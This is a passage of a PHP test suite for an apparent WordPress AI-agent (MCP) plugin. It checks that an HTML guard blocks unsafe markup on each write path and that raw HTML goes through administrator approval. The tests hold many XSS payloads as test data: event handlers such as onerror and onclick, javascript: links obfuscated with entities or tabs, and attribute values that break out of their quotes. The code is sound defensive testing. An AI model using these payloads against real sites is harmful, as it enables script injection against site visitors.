	$b9_juchen = '<!-- wp:paragraph --><p onclick="alert(1)">x</p><!-- /wp:paragraph -->';
	$b9_ins    = $b9_insert( 'ysmcp03-b9-insert', $b9_p( '<p>原本</p>' ) );
	$b9_try(
		'[3] block-insert 回報的 payload：核准前驗證與執行都拒收 ys_mcp_unsafe_html，訊息寫「1 wp:core/paragraph」「‹p› 的事件屬性 onclick」；內容沒動',
		static function () use ( $b9_ins, $b9_juchen, $b9_hash, $b9_content, $b9_err, $b9_unsafe, $b9_msg, $b9_json ) {
			$before = $b9_content( $b9_ins );
			$args   = [ 'post_id' => $b9_ins, 'expected_hash' => $b9_hash( $b9_ins ), 'markup' => $b9_juchen ];
			$a      = YSBlockTools::validate_insert( $args );
			$b      = YSBlockTools::insert( $args );
			$msg    = $b9_msg( $b );
			// 欄位名跟 post-create／post-update 一樣寫 content（端點實測時看到「內容 有不安全的 HTML」，中英混排多一個空白）。
			$ok     = $b9_err( $a, $b9_unsafe ) && $b9_err( $b, $b9_unsafe ) && false !== strpos( $msg, '1 wp:core/paragraph' ) && false !== strpos( $msg, '‹p› 的事件屬性 onclick' ) && 0 === strpos( $msg, 'content 有不安全的 HTML' ) && $before === $b9_content( $b9_ins );
			return $ok ? true : $b9_json( [ $a, $b ] );
		}
	);

	// ═══════════════ 4. 有 unfiltered_html 照樣拒收 ═══════════════
	$b9_uf = $b9_insert( 'ysmcp03-b9-uf', $b9_p( '<p>舊段落</p>' ) );
	$b9_try(
		'[4] post-create（管理員有 unfiltered_html）：回報的 payload 拒收 ys_mcp_unsafe_html，沒有建文章；核准前驗證（ys_validate）就擋',
		static function () use ( $b9_juchen, $b9_err, $b9_unsafe, $b9_count, $b9_ab, $b9_json ) {
			$a  = YSPostTools::create_post( [ 'title' => 'ysmcp03-b9-uf-new', 'content' => $b9_juchen ] );
			$ab = $b9_ab( 'ys-mcp/post-create' );
			$b  = $ab instanceof \WP_Ability ? YSToolCaller::pre_validate( $ab, [ 'title' => 'ysmcp03-b9-uf-new', 'content' => $b9_juchen ] ) : 'no-ability';
			return current_user_can( 'unfiltered_html' ) && $b9_err( $a, $b9_unsafe ) && $b9_err( $b, $b9_unsafe ) && 0 === $b9_count( 'ysmcp03-b9-uf-new' ) ? true : $b9_json( [ $a, $b ] );
		}
	);
	$b9_try(
		'[4] post-update：content 加了 onerror、title 帶 ‹img onerror› 都拒收；內容與標題沒動',
		static function () use ( $b9_uf, $b9_p, $b9_content, $b9_err, $b9_unsafe, $b9_json ) {
			$old = $b9_content( $b9_uf );
			$a   = YSPostTools::update_post( [ 'post_id' => $b9_uf, 'content' => $old . "\n\n" . $b9_p( '<p><img src=x onerror=alert(1)></p>' ) ] );
			$b   = YSPostTools::update_post( [ 'post_id' => $b9_uf, 'title' => 'ysmcp03-b9-uf<img src=x onerror=alert(1)>' ] );
			return $b9_err( $a, $b9_unsafe ) && $b9_err( $b, $b9_unsafe ) && $old === $b9_content( $b9_uf ) && 'ysmcp03-b9-uf' === get_post( $b9_uf )->post_title ? true : $b9_json( [ $a, $b ] );
		}
	);
	$b9_try(
		'[4] block-update：attributes 的 className 逃出引號、inner_html 的 onmouseover 都拒收（核准前驗證也擋）；內容沒動',
		static function () use ( $b9_uf, $b9_hash, $b9_content, $b9_err, $b9_unsafe, $b9_json ) {
			$old = $b9_content( $b9_uf );
			$a   = YSBlockTools::update( [ 'post_id' => $b9_uf, 'expected_hash' => $b9_hash( $b9_uf ), 'path' => '0', 'attributes' => [ 'className' => 'x" onmouseover="alert(1)' ] ] );
			$b   = YSBlockTools::update( [ 'post_id' => $b9_uf, 'expected_hash' => $b9_hash( $b9_uf ), 'path' => '0', 'inner_html' => '<p onmouseover="alert(1)">x</p>' ] );
			$c   = YSBlockTools::validate_update( [ 'post_id' => $b9_uf, 'expected_hash' => $b9_hash( $b9_uf ), 'path' => '0', 'inner_html' => '<p onmouseover="alert(1)">x</p>' ] );
			return $b9_err( $a, $b9_unsafe ) && $b9_err( $b, $b9_unsafe ) && $b9_err( $c, $b9_unsafe ) && $old === $b9_content( $b9_uf ) ? true : $b9_json( [ $a, $b, $c ] );
		}
	);

	// ═══════════════ 5. 每條寫入路徑 ═══════════════
	$b9_onerror = '<img src=x onerror=alert(1)>';
	$b9_entity  = '<a href="&#x6A;avascript:alert(1)">x</a>';
	// 5a 選單項目。
	$b9_menu_made = wp_create_nav_menu( 'ysmcp03-b9-menu' );
	$b9_menu      = is_wp_error( $b9_menu_made ) ? 0 : (int) $b9_menu_made;
	$b9_item      = 0;
	$b9_try(
		'[5] menu-item-add：title 帶 onerror 拒收、沒有新增項目；合法項目照加；menu-item-update 的 description 帶 javascript: 拒收，attr_title 一般文字照改',
		static function () use ( $b9_menu, &$b9_item, $b9_onerror, $b9_err, $b9_unsafe, $b9_json ) {
			if ( $b9_menu <= 0 ) {
				return '建不了選單';
			}
			$a       = YSMenuTools::add_item( [ 'menu_id' => $b9_menu, 'type' => 'custom', 'title' => 'ysmcp03-b9-' . $b9_onerror, 'url' => 'https://example.com/' ] );
			$items   = wp_get_nav_menu_items( $b9_menu, [ 'post_status' => 'any' ] );
			$n_after = is_array( $items ) ? count( $items ) : 0;
			$b       = YSMenuTools::add_item( [ 'menu_id' => $b9_menu, 'type' => 'custom', 'title' => 'ysmcp03-b9-item', 'url' => 'https://example.com/' ] );
			$b9_item = is_array( $b ) ? (int) ( $b['item']['id'] ?? 0 ) : 0;
			$c       = $b9_item > 0 ? YSMenuTools::update_item( [ 'item_id' => $b9_item, 'description' => '<a href="javascript:alert(1)">x</a>' ] ) : null;
			$d       = $b9_item > 0 ? YSMenuTools::update_item( [ 'item_id' => $b9_item, 'attr_title' => '一般說明' ] ) : null;
			$ok      = $b9_err( $a, $b9_unsafe ) && 0 === $n_after && $b9_item > 0 && $b9_err( $c, $b9_unsafe ) && is_array( $d );
			return $ok ? true : $b9_json( [ $a, $n_after, $b, $c, $d ] );
		}
	);
	// 5b Navigation。
	$b9_nav = $b9_insert( 'ysmcp03-b9-nav', '<!-- wp:navigation-link {"label":"首頁","url":"/"} /-->', 'wp_navigation', 'publish' );
	$b9_try(
		'[5] navigation-update：markup 的連結是 javascript: 拒收；navigation-link-add：label 帶 onerror 拒收；合法 link-add 照加',
		static function () use ( $b9_nav, $b9_onerror, $b9_hash, $b9_content, $b9_err, $b9_unsafe, $b9_json ) {
			$old = $b9_content( $b9_nav );
			$a   = YSNavigationTools::update( [ 'navigation_id' => $b9_nav, 'expected_hash' => $b9_hash( $b9_nav ), 'markup' => '<!-- wp:navigation-link {"label":"x","url":"javascript:alert(1)"} /-->' ] );
			$b   = YSNavigationTools::add_link( [ 'navigation_id' => $b9_nav, 'expected_hash' => $b9_hash( $b9_nav ), 'label' => $b9_onerror, 'url' => '/' ] );
			$mid = $b9_content( $b9_nav );
			$c   = YSNavigationTools::add_link( [ 'navigation_id' => $b9_nav, 'expected_hash' => $b9_hash( $b9_nav ), 'label' => '關於', 'url' => '/about/' ] );
			$ok  = $b9_err( $a, $b9_unsafe ) && $b9_err( $b, $b9_unsafe ) && $old === $mid && is_array( $c ) && false !== strpos( $b9_content( $b9_nav ), '關於' );
			return $ok ? true : $b9_json( [ $a, $b, $c ] );
		}
	);
	// 5c GreenShift page-create。
	if ( $b9_gs_on ) {
		add_filter( 'ys_mcp_greenshift_allowed_blocks', $b9_allow );
		$b9_try(
			'[5] greenshift-page-create：GreenShift 區塊＋段落裡的實體 javascript: 拒收，沒有建頁面',
			static function () use ( $b9_gs_el, $b9_p, $b9_entity, $b9_unsafe, $b9_count, $b9_json ) {
				$r    = YSGsWriteTools::page_create( [ 'title' => 'ysmcp03-b9-gs', 'markup' => $b9_gs_el() . "\n\n" . $b9_p( '<p>' . $b9_entity . '</p>' ) ] );
				$code = is_wp_error( $r ) ? (string) $r->get_error_code() : '';
				return ( $b9_unsafe === $code || false !== strpos( $code, 'greenshift' ) ) && 0 === $b9_count( 'ysmcp03-b9-gs' ) ? true : $b9_json( $r );
			}
		);
		remove_filter( 'ys_mcp_greenshift_allowed_blocks', $b9_allow );
	} else {
		$b9_skipped( '[5] greenshift-page-create', 'GreenShift 沒載入' );
	}
	// 5d 媒體。
	$b9_att = (int) wp_insert_attachment(
		[
			'post_title'     => 'ysmcp03-b9-att',
			'post_mime_type' => 'image/png',
			'post_status'    => 'inherit',
			'post_content'   => '',
		],
		false,
		0
	);
	$b9_try(
		'[5] media-update：title 的 ‹script›、caption 的 onerror、description 的實體 javascript: 都拒收；一般 caption 照改',
		static function () use ( $b9_att, $b9_onerror, $b9_entity, $b9_err, $b9_unsafe, $b9_json ) {
			if ( $b9_att <= 0 ) {
				return '建不了附件';
			}
			$a = YSMediaWriteTools::update( [ 'media_id' => $b9_att, 'title' => 'ysmcp03-b9-att<script>alert(1)</script>' ] );
			$b = YSMediaWriteTools::update( [ 'media_id' => $b9_att, 'caption' => $b9_onerror ] );
			$c = YSMediaWriteTools::update( [ 'media_id' => $b9_att, 'description' => '<p>' . $b9_entity . '</p>' ] );
			$d = YSMediaWriteTools::update( [ 'media_id' => $b9_att, 'caption' => '一般說明 <strong>粗體</strong>' ] );
			return $b9_err( $a, $b9_unsafe ) && $b9_err( $b, $b9_unsafe ) && $b9_err( $c, $b9_unsafe ) && is_array( $d ) && '' === (string) get_post( $b9_att )->post_content ? true : $b9_json( [ $a, $b, $c, $d ] );
		}
	);
	// 5e rest-request（核准前驗證）。
	$b9_rest_old = $b9_insert( 'ysmcp03-b9-rest', $b9_p( '<p onclick="track()">舊追蹤</p>' ) );
	$b9_try(
		'[5] rest-request：POST /wp/v2/posts 的 content、title、meta 各自拒收；POST /wp/v2/tags 的 description 拒收；update_item 送回原本就有的 onclick 照收',
		static function () use ( $b9_rest_old, $b9_juchen, $b9_onerror, $b9_content, $b9_p, $b9_err, $b9_unsafe, $b9_json ) {
			$a = YSRestTools::validate( [ 'method' => 'POST', 'path' => '/wp/v2/posts', 'params' => [ 'title' => 'ysmcp03-b9-r', 'content' => $b9_juchen ] ] );
			$b = YSRestTools::validate( [ 'method' => 'POST', 'path' => '/wp/v2/posts', 'params' => [ 'title' => 'ysmcp03-b9-r' . $b9_onerror ] ] );
			$c = YSRestTools::validate( [ 'method' => 'POST', 'path' => '/wp/v2/posts', 'params' => [ 'title' => 'ysmcp03-b9-r', 'meta' => [ 'x' => 'javascript:alert(1)' ] ] ] );
			$d = YSRestTools::validate( [ 'method' => 'POST', 'path' => '/wp/v2/tags', 'params' => [ 'name' => 'ysmcp03-b9-r', 'description' => '<p onclick="x()">x</p>' ] ] );
			$e = YSRestTools::validate( [ 'method' => 'POST', 'path' => '/wp/v2/posts/' . $b9_rest_old, 'params' => [ 'content' => $b9_content( $b9_rest_old ) . "\n\n" . $b9_p( '<p>新段落</p>' ) ] ] );
			$f = YSRestTools::validate( [ 'method' => 'POST', 'path' => '/wp/v2/posts/' . $b9_rest_old, 'params' => [ 'content' => $b9_content( $b9_rest_old ) . "\n\n" . $b9_p( '<p onclick="steal()">新</p>' ) ] ] );
			$ok = $b9_err( $a, $b9_unsafe ) && $b9_err( $b, $b9_unsafe ) && $b9_err( $c, $b9_unsafe ) && $b9_err( $d, $b9_unsafe ) && true === $e && $b9_err( $f, $b9_unsafe );
			return $ok ? true : $b9_json( [ $a, $b, $c, $d, $e, $f ] );
		}
	);
	// 5f 留言回覆。
	$b9_cpost = $b9_insert( 'ysmcp03-b9-comment', $b9_p( '<p>有留言的文章</p>' ), 'post', 'publish' );
	$b9_cid   = (int) wp_insert_comment(
		[
			'comment_post_ID'  => $b9_cpost,
			'comment_content'  => 'ysmcp03-b9 留言',
			'comment_author'   => 'ysmcp03-b9',
			'comment_approved' => 1,
		]
	);
	$b9_try(
		'[5] comment-reply：回覆內容的 javascript: 連結拒收，沒有新增留言',
		static function () use ( $b9_cpost, $b9_cid, $b9_err, $b9_unsafe, $b9_json ) {
			$before = (int) get_comments( [ 'post_id' => $b9_cpost, 'count' => true, 'status' => 'all' ] );
			$r      = YSCommentTools::reply( [ 'comment_id' => $b9_cid, 'content' => '謝謝 <a href="javascript:alert(1)">看這裡</a>' ] );
			$after  = (int) get_comments( [ 'post_id' => $b9_cpost, 'count' => true, 'status' => 'all' ] );
			return $b9_cid > 0 && $b9_err( $r, $b9_unsafe ) && $before === $after ? true : $b9_json( [ $r, $before, $after ] );
		}
	);
	// 5g 分類項目。
	$b9_try(
		'[5] term-create：description 的 onclick 拒收，沒有建標籤',
		static function () use ( $b9_err, $b9_unsafe, $b9_json ) {
			$r = YSTermWriteTools::create( [ 'taxonomy' => 'post_tag', 'name' => 'ysmcp03-b9-tag', 'description' => '<p onclick="x()">說明</p>' ] );
			return $b9_err( $r, $b9_unsafe ) && ! term_exists( 'ysmcp03-b9-tag', 'post_tag' ) ? true : $b9_json( $r );
		}
	);
	// 5h content-update（模組內容模型；只驗證不寫）。
	add_filter( YSContentModels::FILTER, $b9_models );
	YSContentModels::reset();
	$b9_cm = $b9_insert( 'ysmcp03-b9-model', '' );
	update_post_meta( $b9_cm, '_ysmcp03_b9_blocks', wp_slash( (string) wp_json_encode( [ [ 'id' => 'n1', 'type' => 'note', 'data' => [ 'text' => '<img src=x onerror=alert(1)>' ] ], [ 'id' => 'n2', 'type' => 'note', 'data' => [ 'text' => '一般' ] ] ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES ) ) );
	$b9_try(
		'[5] content-update：新寫的 javascript:、onerror 拒收（不靠 richtext 的 wp_kses_post 偷偷拿掉）；只改別的區塊、舊區塊的 onerror 沒動照收',
		static function () use ( $b9_cm, $b9_err, $b9_unsafe, $b9_json ) {
			$g = YSContentTools::get( [ 'post_id' => $b9_cm, 'model' => 'ysmcp03-b9-json' ] );
			if ( ! is_array( $g ) ) {
				return $b9_json( $g );
			}
			$base = [ 'post_id' => $b9_cm, 'model' => 'ysmcp03-b9-json', 'expected_hash' => (string) $g['content_hash'] ];
			$a    = YSContentTools::validate_update( $base + [ 'ops' => [ [ 'op' => 'update', 'uid' => 'n2', 'data' => [ 'text' => '<a href="javascript:alert(1)">x</a>' ] ] ] ] );
			$b    = YSContentTools::validate_update( $base + [ 'ops' => [ [ 'op' => 'insert', 'type' => 'note', 'data' => [ 'text' => '<img src=x onerror=alert(2)>' ] ] ] ] );
			$c    = YSContentTools::validate_update( $base + [ 'ops' => [ [ 'op' => 'update', 'uid' => 'n2', 'data' => [ 'text' => '新的一般文字' ] ] ] ] );
			return $b9_err( $a, $b9_unsafe ) && $b9_err( $b, $b9_unsafe ) && true === $c ? true : $b9_json( [ $a, $b, $c ] );
		}
	);
	// 5i option-update（只檢查不寫）：原本就有的照收。
	add_option( 'ysmcp03_b9_legacy', '<p onclick="track()">舊</p>', '', false );
	$b9_try(
		'[5] option-update（管理員）：‹a href=javascript:› 拒收；舊值就有的 onclick、多加一般 HTML 照收；換成新的 onclick 拒收',
		static function () use ( $b9_err, $b9_unsafe, $b9_json ) {
			$a = YSOptionTools::can_update( [ 'name' => 'ysmcp03_b9_opt', 'value' => '<a href="javascript:alert(1)">x</a>' ] );
			$b = YSOptionTools::can_update( [ 'name' => 'ysmcp03_b9_legacy', 'value' => '<p onclick="track()">舊</p><p>新</p>' ] );
			$c = YSOptionTools::can_update( [ 'name' => 'ysmcp03_b9_legacy', 'value' => '<p onclick="steal()">舊</p>' ] );
			return $b9_err( $a, $b9_unsafe ) && true === $b && $b9_err( $c, $b9_unsafe ) && false === get_option( 'ysmcp03_b9_opt' ) ? true : $b9_json( [ $a, $b, $c ] );
		}
	);
	// 5j site-identity-update。
	$b9_try(
		'[5] site-identity-update：標語帶 ‹script›（sanitize_text_field 會偷偷拿掉）與逃出引號的事件屬性都拒收；標語沒動',
		static function () use ( $b9_tagline, $b9_err, $b9_unsafe, $b9_json ) {
			$a = YSSettingsTools::update_identity( [ 'tagline' => 'ysmcp03-b9 <script>alert(1)</script>' ] );
			// 0.3.0-beta.10：標語是文字欄位，'javascript:alert(1)' 這段文字不再當網址擋（第 14 項：只有網址屬性與網址鍵看 scheme），
			// 測試資料改成原樣放進 HTML 屬性會逃出引號的事件屬性。
			$b = YSSettingsTools::update_identity( [ 'tagline' => 'ysmcp03-b9 x" onmouseover="alert(1)' ] );
			return $b9_err( $a, $b9_unsafe ) && $b9_err( $b, $b9_unsafe ) && (string) get_option( 'blogdescription' ) === $b9_tagline ? true : $b9_json( [ $a, $b ] );
		}
	);
	// 5k post-meta-update。
	register_post_meta(
		'post',
		'ysmcp03_b9_meta',
		[
			'type'         => 'string',
			'single'       => true,
			'show_in_rest' => true,
		]
	);
	$b9_try(
		'[5] post-meta-update：值帶 onerror 拒收、沒寫入；一般文字照寫',
		static function () use ( $b9_uf, $b9_onerror, $b9_err, $b9_unsafe, $b9_json ) {
			$a = YSPostMetaTools::update_meta( [ 'post_id' => $b9_uf, 'meta' => [ 'ysmcp03_b9_meta' => $b9_onerror ] ] );
			$x = (string) get_post_meta( $b9_uf, 'ysmcp03_b9_meta', true );
			$b = YSPostMetaTools::update_meta( [ 'post_id' => $b9_uf, 'meta' => [ 'ysmcp03_b9_meta' => '一般 <strong>文字</strong>' ] ] );
			return $b9_err( $a, $b9_unsafe ) && '' === $x && is_array( $b ) ? true : $b9_json( [ $a, $x, $b ] );
		}
	);
	// 5l 商品描述（WooCommerce、Elementor、YS CART 的描述檢查；原本的正則擋不到實體與斜線分隔）。
	$b9_try(
		'[5] WooCommerce／Elementor／YS CART 的描述檢查：實體 javascript:、‹img/src/onerror›、‹iframe srcdoc› 都擋；一般 HTML 照收',
		static function () use ( $b9_entity, $b9_json ) {
			$bad = [ $b9_entity, '<img/src/onerror=alert(1)>', '<p title="x"><a href="java&#x09;script:alert(1)">x</a></p>' ];
			$out = [];
			foreach ( $bad as $html ) {
				$out[] = [ YSWooHelper::html_violation( $html ), YSElementorRules::html_violation( $html ), YSCartWriteTools::description_violations( $html ) ];
			}
			$ok = true;
			foreach ( $out as $row ) {
				$ok = $ok && null !== $row[0] && null !== $row[1] && [] !== $row[2];
			}
			$good = '<p><strong>粗體</strong> <a href="https://example.com/">連結</a></p>';
			$ok   = $ok && null === YSWooHelper::html_violation( $good ) && null === YSElementorRules::html_violation( $good ) && [] === YSCartWriteTools::description_violations( $good );
			return $ok ? true : $b9_json( $out );
		}
	);
	// 5m check_value。
	$b9_try(
		'[5] check_value：巢狀陣列裡的 onerror 拒收、訊息帶路徑；舊值就有的只警告「既有內容含不安全 HTML」；新的鍵拒收；一般網址照收',
		static function () use ( $b9_unsafe, $b9_msg, $b9_json ) {
			$old = [ 'a' => [ 'b' => '<img src=x onerror=alert(1)>' ] ];
			$a   = YSHtmlGuard::check_value( $old, null, 'value' );
			$b   = YSHtmlGuard::check_value( $old + [ 'c' => 'ok' ], $old, 'value' );
			$c   = YSHtmlGuard::check_value( $old + [ 'c' => 'javascript:alert(1)' ], $old, 'value' );
			$d   = YSHtmlGuard::check_value( [ 'url' => 'https://example.com/?a=1&b=2', 'n' => 3 ], null, 'value' );
			$ok  = is_wp_error( $a ) && $b9_unsafe === $a->get_error_code() && false !== strpos( $b9_msg( $a ), 'value.a.b' )
				&& is_array( $b ) && false !== strpos( implode( ' ', $b ), '既有內容含不安全 HTML' ) && is_wp_error( $c ) && [] === $d;
			return $ok ? true : $b9_json( [ $a, $b, $c, $d ] );
		}
	);
	// 5n 區塊工具碰到既有的不安全 HTML（整篇比）。
	$b9_ops = $b9_insert( 'ysmcp03-b9-ops', $b9_p( '<p onclick="track()">追蹤</p>' ) . "\n\n" . $b9_p( '<p>A</p>' ) . "\n\n" . $b9_p( '<p>B</p>' ) );
	$b9_try(
		'[5] block-move 有既有的 onclick：照搬、警告「既有內容含不安全 HTML」；block-duplicate 複製那塊（多一個）拒收；block-delete 別塊照刪',
		static function () use ( $b9_ops, $b9_hash, $b9_warn, $b9_err, $b9_unsafe, $b9_json ) {
			$a = YSBlockTools::move( [ 'post_id' => $b9_ops, 'expected_hash' => $b9_hash( $b9_ops ), 'path' => '0', 'index' => 3 ] );
			$b = YSBlockTools::duplicate( [ 'post_id' => $b9_ops, 'expected_hash' => $b9_hash( $b9_ops ), 'path' => '2' ] );
			$c = YSBlockTools::delete( [ 'post_id' => $b9_ops, 'expected_hash' => $b9_hash( $b9_ops ), 'path' => '0' ] );
			$ok = is_array( $a ) && false !== strpos( $b9_warn( $a ), '既有內容含不安全 HTML' ) && $b9_err( $b, $b9_unsafe ) && is_array( $c );
			return $ok ? true : $b9_json( [ $a, $b, $c ] );
		}
	);
	$b9_try(
		'[5] block-update inner_html：保留原本的 onclick、只改字照收（警告）；換成新的 onclick 拒收；block-insert 再放一個一樣的 onclick（多一個）拒收',
		static function () use ( $b9_ops, $b9_p, $b9_hash, $b9_content, $b9_node, $b9_warn, $b9_err, $b9_unsafe, $b9_json ) {
			$content = $b9_content( $b9_ops );
			$path    = '';
			foreach ( [ '0', '1' ] as $try ) {
				$node = $b9_node( $content, $try );
				if ( null !== $node && false !== strpos( substr( $content, (int) $node['start'], (int) $node['end'] - (int) $node['start'] ), 'onclick' ) ) {
					$path = $try;
				}
			}
			if ( '' === $path ) {
				return '找不到 onclick 那塊：' . $content;
			}
			$a = YSBlockTools::update( [ 'post_id' => $b9_ops, 'expected_hash' => $b9_hash( $b9_ops ), 'path' => $path, 'inner_html' => '<p onclick="track()">改字</p>' ] );
			$b = YSBlockTools::update( [ 'post_id' => $b9_ops, 'expected_hash' => $b9_hash( $b9_ops ), 'path' => $path, 'inner_html' => '<p onclick="steal()">改字</p>' ] );
			$c = YSBlockTools::insert( [ 'post_id' => $b9_ops, 'expected_hash' => $b9_hash( $b9_ops ), 'markup' => $b9_p( '<p onclick="track()">複製</p>' ) ] );
			$ok = is_array( $a ) && false !== strpos( $b9_warn( $a ), '既有內容含不安全 HTML' ) && $b9_err( $b, $b9_unsafe ) && $b9_err( $c, $b9_unsafe );
			return $ok ? true : $b9_json( [ $a, $b, $c ] );
		}
	);

	// ═══════════════ 6. 允許原始 HTML ═══════════════
	$b9_try(
		'[6] 設定：allow_raw_html 預設 0、在保護欄位（PROTECTED_KEYS）；沒有完整權限的帳號（訪客）改不了',
		static function () use ( $b9_json ) {
			$a = YSSettings::DEFAULTS['allow_raw_html'] ?? null;
			$b = in_array( 'allow_raw_html', YSSettings::PROTECTED_KEYS, true );
			$c = YSSettings::check_protected_change( 0, [ 'allow_raw_html' => 1 ] );
			return 0 === $a && $b && is_wp_error( $c ) && ! YSSettings::can_change_protected( 0 ) ? true : $b9_json( [ $a, $b, $c ] );
		}
	);
	$b9_try(
		'[6] 開關打開：不經 MCP 流程直接呼叫工具照樣拒收（訊息寫要經過核准流程）',
		static function () use ( $b9_set_raw, $b9_juchen, $b9_err, $b9_unsafe, $b9_msg, $b9_count, $b9_json ) {
			$b9_set_raw( 1 );
			try {
				$r = YSPostTools::create_post( [ 'title' => 'ysmcp03-b9-raw-direct', 'content' => $b9_juchen ] );
			} finally {
				$b9_set_raw( 0 );
			}
			return $b9_err( $r, $b9_unsafe ) && false !== strpos( $b9_msg( $r ), '核准流程' ) && 0 === $b9_count( 'ysmcp03-b9-raw-direct' ) ? true : $b9_json( $r );
		}
	);
	$b9_try(
		'[6] 開關打開、階段：核准前記成待核准（警告、pending）；執行時沒消耗核准單拒收；消耗了才收；不接受原始 HTML 的工具（raw_ok=false）照樣拒收；訪客（沒有 unfiltered_html）拒收',
		static function () use ( $b9_set_raw, $b9_juchen, $b9_admin, $b9_unsafe, $b9_json ) {
			$b9_set_raw( 1 );
			$out = [];
			try {
				YSHtmlGuard::begin_validate();
				$out['validate'] = YSHtmlGuard::check_document( $b9_juchen, '', 'content', true );
				$out['pending']  = YSHtmlGuard::pending();
				$out['strict']   = YSHtmlGuard::check_document( $b9_juchen, '', 'content', false );
				YSHtmlGuard::begin_execute( false );
				$out['no_approval'] = YSHtmlGuard::check_document( $b9_juchen, '', 'content', true );
				YSHtmlGuard::begin_validate();
				YSHtmlGuard::check_document( $b9_juchen, '', 'content', true );
				// 審查後：核准單要記這些鍵才放行（YSToolCaller 從核准單讀回傳進來；只放行列到的，見 [12] 核准綁定）。
				YSHtmlGuard::begin_execute( true, YSHtmlGuard::pending_keys() );
				$out['approved'] = YSHtmlGuard::check_document( $b9_juchen, '', 'content', true );
				YSHtmlGuard::begin_validate();
				wp_set_current_user( 0 );
				$out['guest'] = YSHtmlGuard::check_document( $b9_juchen, '', 'content', true );
			} finally {
				wp_set_current_user( $b9_admin );
				YSHtmlGuard::end();
				$b9_set_raw( 0 );
			}
			$ok = is_array( $out['validate'] ) && false !== strpos( implode( ' ', $out['validate'] ), '一定要管理員核准' ) && [] !== $out['pending']
				&& is_wp_error( $out['strict'] ) && is_wp_error( $out['no_approval'] ) && $b9_unsafe === $out['no_approval']->get_error_code()
				&& is_array( $out['approved'] ) && false !== strpos( implode( ' ', $out['approved'] ), '已核准寫入原始 HTML' ) && is_wp_error( $out['guest'] ) && [] === YSHtmlGuard::pending();
			return $ok ? true : $b9_json( $out );
		}
	);
	$b9_try(
		'[6] 核准預覽：有待核准的原始 HTML 時最前面加紅色（danger）列與警告；工具沒有預覽也補一份',
		static function () use ( $b9_json ) {
			$a = YSApprovalPreview::with_raw_html( null, [ 'content：0 wp:core/paragraph ‹p› 的事件屬性 onclick' ] );
			$b = YSApprovalPreview::with_raw_html( [ 'summary' => '建立文章', 'rows' => [ [ 'label' => '標題', 'value' => 'x', 'tone' => '' ] ], 'warnings' => [], 'error' => '', 'notes' => [] ], [ 'a', 'a' ] );
			$c = YSApprovalPreview::with_raw_html( null, [] );
			$ok = is_array( $a ) && 'danger' === ( $a['rows'][0]['tone'] ?? '' ) && '' !== (string) $a['summary'] && is_array( $b ) && 'danger' === ( $b['rows'][0]['tone'] ?? '' ) && '標題' === ( $b['rows'][1]['label'] ?? '' ) && '建立文章' === $b['summary'] && [] !== $b['warnings'] && null === $c;
			return $ok ? true : $b9_json( [ $a, $b, $c ] );
		}
	);
	// YSToolCaller 完整流程：代理綁目前的管理員，post-create 授權設「自動」。
	$b9_made_agent = YSAgentRepository::create( [ 'name' => 'ysmcp03-b9-agent', 'user_id' => $b9_admin ], $b9_admin );
	if ( is_wp_error( $b9_made_agent ) ) {
		$b9_skipped( '[6] YSToolCaller 完整流程', '建立測試代理失敗：' . $b9_made_agent->get_error_message() );
	} else {
		$b9_agent = (int) $b9_made_agent[0];
		YSGrantRepository::replace( $b9_agent, [ 'ys-mcp/post-create' => 'auto' ] );
		YSRequestContext::set( YSAgentRepository::find( $b9_agent ), '127.0.0.1' );
		$b9_names = array_column( YSToolCatalog::list_tools(), 'name' );
		if ( ! in_array( 'ys-mcp__post-create', $b9_names, true ) ) {
			$b9_skipped( '[6] YSToolCaller 完整流程', '管理員的權限上限不含 post-create（站上的存取政策）' );
		} else {
			$b9_rpc = static function ( int $rpc, string $tool, array $args ): array {
				$res  = YSToolCaller::call( $rpc, [ 'name' => 'ys-mcp__' . $tool, 'arguments' => $args ] );
				$text = (string) ( $res['result']['content'][0]['text'] ?? '' );
				preg_match( '/核准單 #(\d+)/u', $text, $m );
				return [
					'error'    => true === ( $res['result']['isError'] ?? null ),
					'text'     => $text,
					'approval' => isset( $m[1] ) ? (int) $m[1] : 0,
				];
			};
			$b9_try(
				'[6] 流程：開關關著，合法內容自動建立（不開單）；回報的 payload 拒收、不開單、沒建文章',
				static function () use ( $b9_rpc, $b9_set_raw, $b9_juchen, $b9_count, $b9_json ) {
					$b9_set_raw( 0 );
					$a = $b9_rpc( 901, 'post-create', [ 'title' => 'ysmcp03-b9-flow-ok', 'content' => '<p>一般</p>' ] );
					$b = $b9_rpc( 902, 'post-create', [ 'title' => 'ysmcp03-b9-flow-raw', 'content' => $b9_juchen ] );
					$ok = ! $a['error'] && 0 === $a['approval'] && 1 === $b9_count( 'ysmcp03-b9-flow-ok' ) && $b['error'] && 0 === $b['approval'] && false !== strpos( $b['text'], '不安全的 HTML' ) && 0 === $b9_count( 'ysmcp03-b9-flow-raw' );
					return $ok ? true : $b9_json( [ $a, $b ] );
				}
			);
			$b9_try(
				'[6] 流程：開關打開，授權自動也強制開核准單、沒寫入；核准單預覽有紅色列、記了發現的鍵；核准後帶單號重送才建立（內容原樣含 onclick）；合法內容照樣自動',
				static function () use ( $b9_rpc, $b9_set_raw, $b9_juchen, $b9_admin, $b9_count, $b9_json ) {
					$b9_set_raw( 1 );
					try {
						$args = [ 'title' => 'ysmcp03-b9-flow-raw', 'content' => $b9_juchen ];
						$r1   = $b9_rpc( 903, 'post-create', $args );
						if ( ! $r1['error'] || $r1['approval'] <= 0 || 0 !== $b9_count( 'ysmcp03-b9-flow-raw' ) ) {
							return '沒有開單：' . $b9_json( $r1 );
						}
						$row = YSApprovalRepository::find( $r1['approval'] );
						$pre = is_array( $row ) ? (string) $row['human_preview'] : '';
						if ( false === strpos( $pre, 'danger' ) || false === strpos( $pre, '不安全的 HTML' ) ) {
							return '核准單預覽沒有紅色列：' . mb_substr( $pre, 0, 300 );
						}
						// 審查後：核准單記了要核准的發現的鍵（執行時只放行這些）。
						if ( [] === YSApprovalPreview::raw_html_keys( $pre ) ) {
							return '核准單沒有記 raw_html_keys：' . mb_substr( $pre, 0, 300 );
						}
						YSApprovalRepository::approve( $r1['approval'], $b9_admin, 24 );
						$r2    = $b9_rpc( 904, 'post-create', $args + [ YSToolCatalog::APPROVAL_ARG => $r1['approval'] ] );
						$found = get_posts( [ 'title' => 'ysmcp03-b9-flow-raw', 'post_type' => 'post', 'post_status' => 'any', 'numberposts' => 1 ] );
						$made  = [] !== $found && false !== strpos( (string) $found[0]->post_content, 'onclick="alert(1)"' );
